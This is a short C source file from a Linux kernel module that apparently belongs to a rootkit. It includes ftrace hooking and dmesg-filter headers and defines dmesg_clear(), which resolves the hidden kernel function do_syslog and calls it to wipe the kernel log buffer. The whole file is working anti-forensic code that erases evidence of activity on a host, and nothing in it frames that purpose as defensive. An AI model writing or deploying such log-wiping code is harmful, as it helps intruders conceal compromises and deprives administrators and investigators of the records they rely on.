#include <linux/module.h>
#include <linux/uaccess.h>

#include "ftrace_helper.h"
#include "dmesg_filter.h"

void dmesg_clear(void)
{
	int (*fn)(int type, char __user *buf, int len, int source);

	fn = (void *)resolve_sym("do_syslog");
	if (!fn)
		return;
	fn(5, NULL, 0, 1);
}
